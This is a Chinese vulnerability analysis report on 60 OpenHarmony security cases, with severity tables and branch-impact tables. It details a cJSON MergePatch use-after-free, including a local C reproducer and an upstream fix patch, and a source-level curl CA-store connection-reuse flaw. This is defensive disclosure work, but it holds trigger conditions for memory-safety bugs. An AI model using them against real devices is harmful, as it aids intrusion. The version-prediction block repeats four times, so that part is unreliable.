# OpenHarmony 漏洞分析报告

生成日期：2026-12-17（首版 2026-10-15；10-22 重生成分支判定；12-11 至 12-17 逐条核验 PoC 并补入三十六条新发现（第 25-60 条））
工具版本：WildTrace master（分支判定按证据强度分层）
分析范围：60 个案例（公开 CVE 缺口回验 16 条 + 新发现 44 条），另附 9 条公开 CVE 补充回验（附录一，合计公开 CVE 回验 25 条）；修复补丁见 `patches/`；案例证据层级：真库 21、重建库 10、等价 16、源级 13

> **PoC 列同时标证据层级**（2026-12-11 至 12-14 逐条实测复核后的口径）：**✅ 真库 21**＝有可执行 PoC 且在真实 `.so` 上复现（IPC `0x218c4`、UDMF `0x1718a`、HiAppEvent `0xdc9a`、bundle、openssl libcrypto、image_framework P010 预算回绕真库 SIGSEGV（`libimage_native`）、image CJ 属性空 `head` 真库 SIGSEGV（`libcj_image_ffi`）、ability CJ Want 空 `elementName` 真库 SIGSEGV（`libcj_ability_ffi`）、UDMF record SetDetails 空 `head` 真库 SIGSEGV（`libcj_unified_data_channel_ffi`）、UDMF record null type 真库 SIGSEGV（`libcj_unified_data_channel_ffi`）、color_manager CJ FFI 空 `errCode` 真库 SIGSEGV（`libcj_color_manager_ffi`）、bundle CJ zip/gzip/checksum 空 `errCode` 真库 SIGSEGV（`libcj_bundle_manager_ffi`）、IPC CJ 写数组 len 回绕真库 UBSan trap SIGILL（`libcj_ipc_ffi`）、ability CJ Want Getter 空句柄真库 SIGSEGV（`libcj_ability_ffi`）、image RGBA1010102 中间缓冲 uint32 回绕真库 SIGSEGV（`libimage_native`）、ImageFormatConvert P010 目标尺寸不一致真库 SIGSEGV（`libimage_native`）、ability CJ ApplicationContext FFI 空 `errCode` 真库 SIGSEGV（`libcj_ability_ffi`）、image CJ ImageSource/ImageCreator/Picture/Metadata FFI 空 `errCode` 真库 SIGSEGV（`libcj_image_ffi`）、ImageFormatConvert RGB stride 未校验真库 SIGSEGV（`libimage_native`）、UDMF CJ 释放函数族空指针真库 SIGSEGV（`libcj_unified_data_channel_ffi`）、ImageFormatConvert P010 swap 目标缓冲尺寸不一致真库 SIGSEGV（`libimage_native`））；**✅ 重建库 10**＝在「OH 源码 + 必要组件 + ASan」重建的库上复现（ffmpeg 的 iamf/rscc/ty、cjson、i18n、webview、hiappevent params、bundle NDK、os_account、common_event_service）；**✅ 等价 16**＝KV（受 AbilityRuntime 上下文隔离，未进真库）、samgr_lite（ParseSysCap 释放后读取）、usbfn_cfgmgr（RegisterProp 按值传 NULL 指针）、calendar（CArrEventfree 按元素地址 free）、audio_usb_mixer（BuildMixerUnitCtl kcontrol 按值传）、camera_requestbuffer（RequestBuffer 失败后解引用空 sb）、photos（HmcRemoveDirTree 路径进 snprintf 格式串）、av_session（CArray 元素 size 为负进 vector）、tee_os_kernel（procmgr handle_wait free 后 unlock 内嵌 mutex）、dsoftbus（SetCompressFlag 按对端串长做 strncmp）、usb_ddk（InitVerifyAccessToken 失败分支未复位悬垂函数指针）、ability_runtime（QueryEntityInfo queryType 绕过 byProperty 判空致 AMS 空指针崩溃）、bundle_framework（ParseRouterArray 值拷贝深层 routerMap 导致栈溢出）、security_asset（ProcessGroupIds 对 2048 项 assetAccessGroups 无容量检查致 512 项堆数组越界）、graphic_2d（OPENGL_WRAPPER_ENABLE_GL4 mesa 分发宏调用空 EGL 表项）、relational_store（ValueTypeToValueObjectBlob 对 Uint8Array.head 未判空）；**源级 13**＝只到源码级，无可执行触发器，原因逐案注明（ffmpeg 9 条：cfhd 缺上游样本、nvdec 需硬件、其余 7 条为裁剪构建/复现受阻；curl 2 条缺 TLS 后端或依赖；installd 为 root 守护进程；netmanager_ext 为系统 SA 需 IPC/SELinux 环境）。
> **重建库**＝在「OH 源码 + 打开所需组件 + ASan」重建的库上复现。被测代码与 OH 检出逐字节一致，但**不是** OH 发布的那份 `.so`，故单列一档、不并入「真库」。重建脚本与证据：`tools/harness/repro/ffmpeg/build_all_cases.sh`（ffmpeg 12 条所需组件全开）、`tools/harness/repro/thirdparty/run_cjson.sh`、`tools/harness/repro/bundle_ndk/build.sh`；证据目录 `tools/harness/repro/*/evidence/`。
> HiAppEvent 的库在当前构建配置下没有对应 ninja 目标，该行证据取自 2026-10-03/04 归档的 gdb 记录，未能本轮复跑。

> **源级案例的直接原因（2026-12-10 实测）**：OH 版 ffmpeg 是裁剪构建。`tools/harness/repro/ffmpeg/probe_cases.c` 在已构建的
> `libohosffmpeg.z.so` 上探测：`cfhd`、`rscc`、`h264_nvdec` 三个解码器与 `iamf`、`ty` 两个解复用器**全部 MISSING**，
> 对照组 `h264` 解码器与 `matroska` 解复用器均 present。这几条案例所需的编解码器不在本机构建的库里，属构建裁剪
> 导致的环境边界，而非未着手。2026-12-11 已按此重建（同源码 + 打开 rscc/iamf/ty + ASan）：rscc、iamf、ty 三条复现成功，证据层级升为「重建库」，详见各案第 3 节（ty 的 PoC 已重写为自生成最小 TY 流并真正驱动解复用器，原文件为占位实现）；cfhd 需上游样本 `cfhd_transform2_output_width_oob.avi`（本机无）、nvdec 需 NVIDIA 硬件解码路径，两条仍为源级。

## 分析对象与版本窗口

本报告的分析对象是 OpenHarmony 主干代码的逐组件检出，而非某一个全量提交：各组件的
检出/校验提交不同（随检出时点而变），逐案记录如下，便于评审按提交复算。

| 组件 | 案例数 | 其中可执行 PoC |
|---|---|---|
| third_party/ffmpeg | 12 | 3 |
| foundation/bundlemanager/bundle_framework | 5 | 4 |
| third_party/curl | 2 | 0 |
| base/hiviewdfx/hiappevent | 2 | 2 |
| third_party/cJSON | 1 | 1 |
| third_party/openssl | 1 | 1 |
| foundation/communication/ipc/interfaces/innerkits/cj | 2 | 2 |
| foundation/distributeddatamgr/udmf | 4 | 4 |
| foundation/distributeddatamgr/kv_store | 1 | 1 |
| base/global/i18n | 1 | 1 |
| base/web/webview | 1 | 1 |
| foundation/distributeddatamgr/relational_store | 1 | 1 |
| base/account/os_account | 1 | 1 |
| foundation/systemabilitymgr/samgr_lite | 1 | 1 |
| drivers/peripheral/usb | 2 | 2 |
| applications/standard/calendardata | 1 | 1 |
| drivers/hdf_core | 1 | 1 |
| base/notification/common_event_service | 1 | 1 |
| drivers/peripheral/camera | 1 | 1 |
| foundation/communication/netmanager_ext | 1 | 0 |
| applications/standard/photos | 1 | 1 |
| foundation/multimedia/av_session | 1 | 1 |
| base/tee/tee_os_kernel | 1 | 1 |
| foundation/communication/dsoftbus | 1 | 1 |
| foundation/multimedia/image_framework | 7 | 7 |
| foundation/ability/ability_runtime | 4 | 4 |
| base/security/asset | 1 | 1 |
| foundation/graphic/graphic_2d | 2 | 2 |
| **合计** | **60** | **47** |

> 检出提交与版本快照逐案记录在 `cases/<case>/case.json`；2026-12-11 至 12-15 新增的三条（relational_store、installd、bundle NDK）来自同一份主干检出，提交号见对应 case.json 的 `evidence_locations` 与分支证据字段。

扫描与复核时间窗口：2026-09-22 至 2026-12-17（12-11 至 12-17 为逐条 PoC 核验期）。覆盖三批代码——dsoftbus 主扫描（1,737
文件 / 681,529 行）、CJ FFI 清扫集（714 文件 / 173,901 行）、CVE 富集 6 组件（2,339,964
行）；逐批规模与耗时见《工具性能说明》。

口径说明：

- 提交号取完整 40 位的前 12 位，完整值与分支证据见 `cases/<case>/case.json` 的
  `expected_commit` 与 `branch_evidence`；curl、ffmpeg 两批按社区快照检出。
- 「可执行 PoC」指第 3 节给出可编译运行的 PoC，括号内为该案的证据层级（真库 / 等价）；
  标「源级」者为源码级缺口确认，未产出运行级 PoC，原因逐案注明。
- 修复补丁统一存放于 `patches/<case>.patch`，第 5 节内联同一份内容。
- 分支影响见各案第 4 节：只声明有证据的结论，缺证据一律写 unknown，不作安全结论。
  分支结论按证据强度分五级标注——**运行实证**（master 树真库/重建库/等价库复现）、**源码实证**（master 树三侧源码对照）、
  **分支源码核验**（第三方组件逐分支取 raw 源码，整文件 sha256 固化并核对漏洞形态）、**符号探测**（原生组件取分支 raw 源码
  核对漏洞函数/形态在位，有字节数与行号，未固化整文件 sha256）、**版本推定**（仅 manifest 钉版 → README 版本 → kb 区间；
  因回移不改版本号，不作受影响终判）。五者不可互换；2026-12-17 已将原 72 格钉版 affected 与 8 格钉版 not_affected
  逐格补做分支源码核验，版本推定现为 0 格；全量分层计数见《版本分支影响矩阵》的五列。

## 案例总览

| # | 案例 | CVE | CWE | 组件 | 发现方式 | 严重程度 | PoC / 运行证据 |
|---|---|---|---|---|---|---|---|
| 1 | cjson_merge_alias | CVE-2026-87933 | CWE-416 | third_party/cJSON | 缺口回验 | High (8.1) | ✅ 重建库（ASan UAF） |
| 2 | curl_native_ca_reuse | CVE-2026-80231 | CWE-488 | third_party/curl | 缺口回验 | Medium (4.8) | 源级 |
| 3 | curl_psl_supercookie | CVE-2026-82209 | CWE-201 | third_party/curl | 缺口回验 | Low (3.7) | 源级（依赖缺失，未执行） |
| 4 | ffmpeg_cfhd_transform2_width_oob | CVE-2026-70632 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 5 | ffmpeg_dvbsub_parser_capacity_overflow | CVE-2026-70628 | CWE-190 (leading to CWE-787) | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级（未能复现，见第 3 节） |
| 6 | ffmpeg_floodfill_point_stack_oob | CVE-2026-65705 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级（未能复现，见第 3 节） |
| 7 | ffmpeg_hqdn3d_dynamic_size_oob | CVE-2026-66036 | CWE-122 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级（未能复现，见第 3 节） |
| 8 | ffmpeg_iamf_count_label_dos | CVE-2026-66037 | CWE-400 (unbounded allocation DoS) | third_party/ffmpeg | 缺口回验 | Medium (6.5) | ✅ 重建库 |
| 9 | ffmpeg_lcldec_zlib_tail_disclosure | CVE-2026-66038 | CWE-908 | third_party/ffmpeg | 缺口回验 | Medium (6.5) | 源级（未能复现，见第 3 节） |
| 10 | ffmpeg_nvdec_sep_ref_doublefree | CVE-2026-64832 | CWE-415 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 11 | ffmpeg_quirc_resize_oob | CVE-2026-66041 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级（未能复现，见第 3 节） |
| 12 | ffmpeg_rscc_short_deflate_uninit_leak | CVE-2026-70629 | CWE-908 | third_party/ffmpeg | 缺口回验 | Medium (6.5) | ✅ 重建库 |
| 13 | ffmpeg_swaprect_temp_row_oob | CVE-2026-65706 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级（复现失败，见第 3 节） |
| 14 | ffmpeg_ty_ac3_trim_underflow | CVE-2026-65704 | CWE-191 (underflow leading to CWE-787) | third_party/ffmpeg | 缺口回验 | High (8.8) | ✅ 重建库 |
| 15 | ffmpeg_wmaenc_extradata_padding | CVE-2026-52296 | CWE-125 | third_party/ffmpeg | 缺口回验 | Medium (6.5) | 源级（未能复现，见第 3 节） |
| 16 | hiappevent_ffi_watcher_null_filter | 新发现 | CWE-476 | base/hiviewdfx/hiappevent | 缺口回验 | Medium (5.5) | ✅ 真库（归档） |
| 17 | ipc_cj_array_null_validation | 新发现 | CWE-476 | foundation/communication/ipc/interfaces/innerkits/cj | 缺口回验 | Medium (5.5) | ✅ 真库 |
| 18 | kv_ffi_array_validation | 新发现 | CWE-476 | foundation/distributeddatamgr/kv_store | 缺口回验 | Medium (5.5) | ✅ 等价（ASan） |
| 19 | openssl_ocb_oneshot_iv_discard | CVE-2026-45445 | CWE-325 | third_party/openssl | 缺口回验 | High (7.4) | ✅ 真库 |
| 20 | udmf_ffi_setproperties_null_tag | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 缺口回验 | Medium (5.5) | ✅ 真库 |
| 21 | hiappevent_cj_params_null_head | 新发现 | CWE-476 | base/hiviewdfx/hiappevent | CJ FFI 扫描 → 调用链核验 | Medium (5.5) | ✅ 重建库 |
| 22 | i18n_cj_ffi_null_cstr | 新发现 | CWE-476 | base/global/i18n | 新模式族 P12 扫描 → 逐入口核验 | Medium (5.5) | ✅ 重建库 |
| 23 | webview_cj_ffi_null_cstr | 新发现 | CWE-476 | base/web/webview | 模式族 P12 全树扫描 → 逐入口核验 | Medium (5.5) | ✅ 重建库 |
| 24 | bundle_cj_ffi_null_cstr | 新发现 | CWE-476 | foundation/bundlemanager/bundle_framework | 模式族 P12 全树扫描 → 逐入口核验 | Medium (5.5) | ✅ 真库 |
| 25 | rdb_cj_blob_null_head | 新发现 | CWE-476 | foundation/distributeddatamgr/relational_store | 稀有模式 P1_null_len → 逐层追可达性 + 等价 ASan | Medium (5.5) | ✅ 等价（ASan） |
| 26 | installd_copydir_dest_symlink | 新发现 | CWE-59 / CWE-367 | foundation/bundlemanager/bundle_framework | P11 特权路径模式 → 人工核读 | High (7.0) | 源级（root 守护进程，无法隔离驱动） |
| 27 | bundle_ndk_resourceinfo_int_overflow | 新发现 | CWE-190 / CWE-787 | foundation/bundlemanager/bundle_framework | P7_alloc_overflow（全树 4 处）→ 逐处核读 | Medium (5.5) | ✅ 重建库（ASan） |
| 28 | osaccount_cj_setdataparameters_null_head | 新发现 | CWE-476 | base/account/os_account | v9 P1_null_len 剩余命中 → 核读 | Medium (5.5) | ✅ 重建库 |
| 29 | samgr_lite_syscap_uaf | 新发现 | CWE-416 | foundation/systemabilitymgr/samgr_lite | v9 P8_cross_uaf → 核读 + 等价 ASan | Medium (5.1) | ✅ 等价（ASan） |
| 30 | usbfn_cfgmgr_registerprop_null_deref | 新发现 | CWE-476 / CWE-401 | drivers/peripheral/usb | v9 P6_null_deref → 核读 + 等价 ASan | Medium (5.5) | ✅ 等价（ASan） |
| 31 | calendar_cj_eventfree_invalid_free | 新发现 | CWE-416 / CWE-590 | applications/standard/calendardata | v9 P3_nested_deref → 同循环发现 free(&head[i]) + 等价 ASan | Medium (5.1) | ✅ 等价（ASan） |
| 32 | audio_usb_mixer_buildunitctl_null_deref | 新发现 | CWE-476 | drivers/hdf_core | v9 P6_null_deref → 核读 + 等价 ASan | Medium (5.5) | ✅ 等价（ASan） |
| 33 | comevent_cj_setdataparameters_null_head | 新发现 | CWE-476 | base/notification/common_event_service | cjffi_sweep lead → 核读 + 重建库 | Medium (5.5) | ✅ 重建库 |
| 34 | camera_requestbuffer_null_deref | 新发现 | CWE-476 | drivers/peripheral/camera | 候选文档 20261209 → 核读 + 等价 ASan | Medium (5.5) | ✅ 等价（ASan） |
| 35 | netmanager_ext_networkslice_missing_authz | 新发现 | CWE-862 | foundation/communication/netmanager_ext | SA 反查（sa_profile 枚举 + stub 闸门）→ 核读 | Medium (6.6) | 源级 |
| 36 | photos_imageeditor_format_string | 新发现 | CWE-134 | applications/standard/photos | v9 P9_format_string → 核读 + 等价 ASan | Medium (4.4) | ✅ 等价（ASan） |
| 37 | avsession_cj_array_negsize | 新发现 | CWE-1284 | foundation/multimedia/av_session | cjffi_sweep lead → 核读 + 等价 ASan | Medium (5.5) | ✅ 等价（ASan） |
| 38 | tee_os_kernel_procmgr_unlock_after_free | 新发现 | CWE-416 | base/tee/tee_os_kernel | v9 P8_use_after_free → 核读 + 等价 ASan | High (7.1) | ✅ 等价（ASan） |
| 39 | dsoftbus_compress_flag_prefix_cmp | 新发现 | CWE-697 | foundation/communication/dsoftbus | v9 P11_cmp_bypass → 核读 + 等价 harness | Low (3.5) | ✅ 等价（ASan） |
| 40 | usb_ddk_permission_dangling_fnptr | 新发现 | CWE-672 | drivers/peripheral/usb | 人工核读（P10 复核时发现）→ 等价 harness | Medium (5.3) | ✅ 等价（SIGSEGV） |
| 41 | image_framework_p010_budget_wrap | 新发现 | CWE-190 / CWE-787 | foundation/multimedia/image_framework | 快照缺口复核（上游加固 abcf51c4/dbbfec05）→ 等价 ASan + 真库 libimage_native SIGSEGV | Medium (5.3) | ✅ 真库（SIGSEGV） |
| 42 | insight_intent_query_type_null_deref | 新发现 | CWE-476 | foundation/ability/ability_runtime | 快照缺口复核（上游修复 7cdf147c）→ 等价 ASan | Medium (4.4) | ✅ 等价（ASan） |
| 43 | bundle_router_map_deep_copy_stack_overflow | 新发现 | CWE-674 | foundation/bundlemanager/bundle_framework | 快照缺口复核（上游加固 87847710 / MR !12628）→ 等价 ASan | Medium (5.5) | ✅ 等价（ASan） |
| 44 | asset_group_ids_overflow | 新发现 | CWE-787 / CWE-125 | base/security/asset | 快照缺口复核（上游修复 7ca53ef3）→ 等价 ASan | High (7.1) | ✅ 等价（ASan） |
| 45 | egl_mesa_null_hook | 新发现 | CWE-476 | foundation/graphic/graphic_2d | 快照缺口复核（上游修复 9c208058）→ 等价 ASan | Medium (4.7) | ✅ 等价（ASan） |
| 46 | image_cj_props_null_head | 新发现 | CWE-476 | foundation/multimedia/image_framework | 真库库审计（libcj_image_ffi 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 47 | ability_cj_want_null_element | 新发现 | CWE-476 | foundation/ability/ability_runtime | 真库库审计（libcj_ability_ffi 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 48 | udmf_record_details_null_head | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 真库库审计（libcj_unified_data_channel_ffi 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 49 | udmf_record_null_type | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 真库库审计（record 构造/GetType）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 50 | color_cj_null_errptr | 新发现 | CWE-476 | foundation/graphic/graphic_2d | 真库库审计（libcj_color_manager_ffi 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 51 | bundle_cj_zip_null_errptr | 新发现 | CWE-476 | foundation/bundlemanager/bundle_framework | 真库库审计（libcj_bundle_manager_ffi zip/gzip 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 52 | ipc_cj_write_array_len_overflow | 新发现 | CWE-190 / CWE-125 | foundation/communication/ipc/interfaces/innerkits/cj | 真库库审计（libcj_ipc_ffi Write*Array 容量预检）→ 真库 UBSan trap SIGILL | Medium (5.5) | ✅ 真库 |
| 53 | ability_cj_getwantinfo_null_handle | 新发现 | CWE-476 | foundation/ability/ability_runtime | 真库库审计（libcj_ability_ffi Want Getter 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 54 | image_rgba1010102_budget_wrap | 新发现 | CWE-190 / CWE-787 | foundation/multimedia/image_framework | 真库库审计（libimage_native NV12ToRGBA1010102 导出）→ 真库 SIGSEGV | Medium (5.3) | ✅ 真库 |
| 55 | image_convert_dest_size_mismatch_p010 | 新发现 | CWE-787 / CWE-122 | foundation/multimedia/image_framework | 真库库审计（libimage_native ConvertImageFormat 导出）→ 真库 SIGSEGV | Medium (5.3) | ✅ 真库 |
| 56 | ability_cj_context_null_errptr | 新发现 | CWE-476 | foundation/ability/ability_runtime | 真库库审计（libcj_ability_ffi ApplicationContext 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 57 | image_cj_null_errptr | 新发现 | CWE-476 | foundation/multimedia/image_framework | 真库库审计（libcj_image_ffi ImageSource 导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 58 | image_stride_oob_read | 新发现 | CWE-125 | foundation/multimedia/image_framework | 真库库审计（libimage_native ConvertImageFormat stride 路径）→ 真库 SIGSEGV | Medium (6.1) | ✅ 真库 |
| 59 | udmf_cj_free_null | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 真库库审计（libcj_unified_data_channel_ffi 释放函数导出）→ 真库 SIGSEGV | Medium (5.5) | ✅ 真库 |
| 60 | image_p010_swap_bufsize_oob | 新发现 | CWE-125 | foundation/multimedia/image_framework | 真库库审计（libimage_native RGBA1010102ToNV21P010 导出）→ 真库 SIGSEGV | Medium (6.1) | ✅ 真库 |

## cjson_merge_alias

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/cJSON |
| 源码文件 | cJSON_Utils.c |
| 关键行号 | 1325-1330 |
| CVE 编号 | CVE-2026-87933 |
| CWE 分类 | CWE-416 |
| 严重程度 | High（CVSS 3.1 基础分 8.1，`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`） |
| 评级依据 | 库 API 被应用以不可信 JSON 调用；触发需别名模式与调用方持有双指针，AC:H |

> 源码片段：见 `cJSON_Utils.c`（关键行号 1325-1330）。源码级证据记录：consume_target_before_duplicate: cJSON_Utils.c:1325-1330；recursive_child_deallocation: cJSON.c:253-280

### 2. 漏洞详细描述

Non-object patch aliases a target-owned subtree or the target itself. Patch only fixes that branch; object-alias cases and product callers need separate review.

**触发条件**：patch 参数为待合并 target 的内部子节点（如经 cJSON_GetObjectItem(target, k) 取出的子树），cJSON_Delete(target) 先释放含 patch 的整树、cJSON_Duplicate(patch) 随后读取已释放节点；配置合并/动态 patch 类业务以取自 target 的节点为 patch 即触发，上游公告标注远程可发起。

**影响路径**：业务 JSON 处理路径调用 cJSONUtils_MergePatch 且 patch 来源于 target 内部子树：攻击者构造 JSON 文档诱导业务以'取自 target 的子节点'为 patch 发起合并 → UAF；实际影响取决于调用方使用方式与堆布局。

### 3. PoC 源代码

```c
/* Local regression reproducer for the public cJSON MergePatch alias issue.
 * Fixed, tiny inputs only. No network, external input, or exploit payload.
 * In alias modes the library consumes target AND its borrowed patch subtree.
 * The caller deliberately never deletes either stale pointer after merging.
 */
#include <stdio.h>
#include <string.h>
#include "cJSON.h"
#include "cJSON_Utils.h"

int main(int argc, char **argv)
{
    cJSON *target = NULL, *patch = NULL, *result = NULL, *expected = NULL;
    const char *want = NULL;
    int owns_patch = 0, sensitive = 0, ok;
    if (argc < 2 || argc > 3) return 64;
    if (argc == 3) {
        if (strcmp(argv[2], "sensitive")) return 64;
        sensitive = 1;
    }
    if (!strcmp(argv[1], "subtree")) {
        target = cJSON_Parse("{\"payload\":[1,2,3],\"keep\":true}");
        if (!target) return 70;
        patch = cJSON_GetObjectItemCaseSensitive(target, "payload");
        want = "[1,2,3]";
    } else if (!strcmp(argv[1], "scalar-subtree")) {
        target = cJSON_Parse("{\"payload\":7}");
        if (!target) return 70;
        patch = cJSON_GetObjectItemCaseSensitive(target, "payload");
        want = "7";
    } else if (!strcmp(argv[1], "self-array")) {
        target = cJSON_Parse("[1,2,3]");
        patch = target;
        want = "[1,2,3]";
    } else if (!strcmp(argv[1], "independent")) {
        target = cJSON_Parse("{\"a\":1}");
        patch = cJSON_Parse("[{\"b\":2}]");
        owns_patch = 1;
        want = "[{\"b\":2}]";
    } else if (!strcmp(argv[1], "detached")) {
        target = cJSON_Parse("{\"payload\":[1,2,3]}");
        if (!target) return 70;
        patch = cJSON_DetachItemFromObjectCaseSensitive(target, "payload");
        owns_patch = 1;
        want = "[1,2,3]";
    } else if (!strcmp(argv[1], "object-merge")) {
        target = cJSON_Parse("{\"a\":1,\"keep\":[1,2]}");
        patch = cJSON_Parse("{\"a\":2,\"add\":3}");
        owns_patch = 1;
        want = "{\"a\":2,\"keep\":[1,2],\"add\":3}";
    } else if (!strcmp(argv[1], "object-delete")) {
        target = cJSON_Parse("{\"a\":1,\"keep\":2}");
        patch = cJSON_Parse("{\"a\":null}");
        owns_patch = 1;
        want = "{\"keep\":2}";
    } else return 64;
    if (!target || !patch) {
        if (owns_patch) cJSON_Delete(patch);
        cJSON_Delete(target);
        return 70;
    }
    result = sensitive ? cJSONUtils_MergePatchCaseSensitive(target, patch)
                       : cJSONUtils_MergePatch(target, patch);
    /* MergePatch may destroy target. Never use/delete target again. */
    target = NULL;
    if (!owns_patch) patch = NULL;
    expected = cJSON_Parse(want);
    ok = result && expected && cJSON_Compare(result, expected, 1);
    cJSON_Delete(result);
    cJSON_Delete(expected);
    if (owns_patch) cJSON_Delete(patch);
    if (!ok) return 71;
    printf("CASE_OK %s %s\n", argv[1], sensitive ? "sensitive" : "normal");
    return 0;
}

```

**PoC 使用方法**：
使用工作台 cJSON 隔离验证，或 tools/cjson_case.py prepare / run / verify-runtime；源码提交必须匹配 case.json。

### 4. 影响分析

**影响的代码模块**：third_party/cJSON

**影响的功能模块**：cJSON

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 0c2c9df 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复（补丁见 `patches/cjson_merge_alias.patch`）

**修复补丁**（`patches/cjson_merge_alias.patch`）：
```diff
--- a/cJSON_Utils.c
+++ b/cJSON_Utils.c
@@ -1325,8 +1325,9 @@
     if (!cJSON_IsObject(patch))
     {
         /* scalar value, array or NULL, just duplicate */
+        cJSON *duplicate = cJSON_Duplicate(patch, 1);
         cJSON_Delete(target);
-        return cJSON_Duplicate(patch, 1);
+        return duplicate;
     }
 
     if (!cJSON_IsObject(target))

```

---

## curl_native_ca_reuse

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/curl |
| 源码文件 | lib/vtls/vtls.c |
| 关键行号 | 176 |
| CVE 编号 | CVE-2026-80231 |
| CWE 分类 | CWE-488 |
| 严重程度 | Medium（CVSS 3.1 基础分 4.8，`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N`） |
| 评级依据 | TLS 证书校验走复用路径；攻击者需能提供证书链，AC:H，影响限于信道可信度 |

> 源码片段：见 `lib/vtls/vtls.c`（关键行号 176）。源码级证据记录：native_ca_store appears only in setopt.c:2470/2485 (option assignment) and urldata.h:340 (field definition) plus legitimate backend reads (gtls.c/openssl.c/wolfssl.c/doh.c); the connection-reuse comparison match_ssl_primary_config() at lib/vtls/vtls.c:176 lists every other ssl_primary_config field but omits native_ca_store

### 2. 漏洞详细描述

libcurl reuses an HTTPS connection without checking that both requests used the same CURLSSLOPT_NATIVE_CA disposition, so the second request may be validated in a weaker CA-store context than requested.

**触发条件**：同一主机先后两次 HTTPS 请求间混用 CURLSSLOPT_NATIVE_CA 开关（默认 CA → NATIVE_CA 或反向）；该选项仅 Schannel/GnuTLS 等特定 TLS 后端支持，运行级复现需对应后端环境（Linux 最小构建不触发，本案如实申报为源级）。

**影响路径**：应用在不同请求间对同一主机混用 NATIVE_CA 设置：OH 检出连接匹配逻辑未比较 native_ca_store（grep 零出现；上游 vtls_config.c:144 已修），第二个请求复用既有连接，证书校验语境与请求方指定 CA 来源不一致。

### 3. PoC 源代码

> ⚠️ 本案 PoC 为源码级对照验证，无可执行触发器（原因见下）

**PoC 使用方法**：
源级三侧对照（无运行级 PoC，如实申报）：a) 上游 curl master vtls_config.c:144 连接比较含 native_ca_store；b) OH 检出 grep -rn native_ca_store 仅 setopt.c 两处赋值与 urldata.h 字段定义，连接匹配零出现；c) 官方受影响清单含 8.8.0（OH 快照基线）。运行级复现路径：Windows+Schannel 下同主机两请求切换 CURLSSLOPT_NATIVE_CA，CURLINFO_NUM_CONNECTS 观测复用差异。

### 4. 影响分析

**影响的代码模块**：third_party/curl

**影响的功能模块**：curl

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
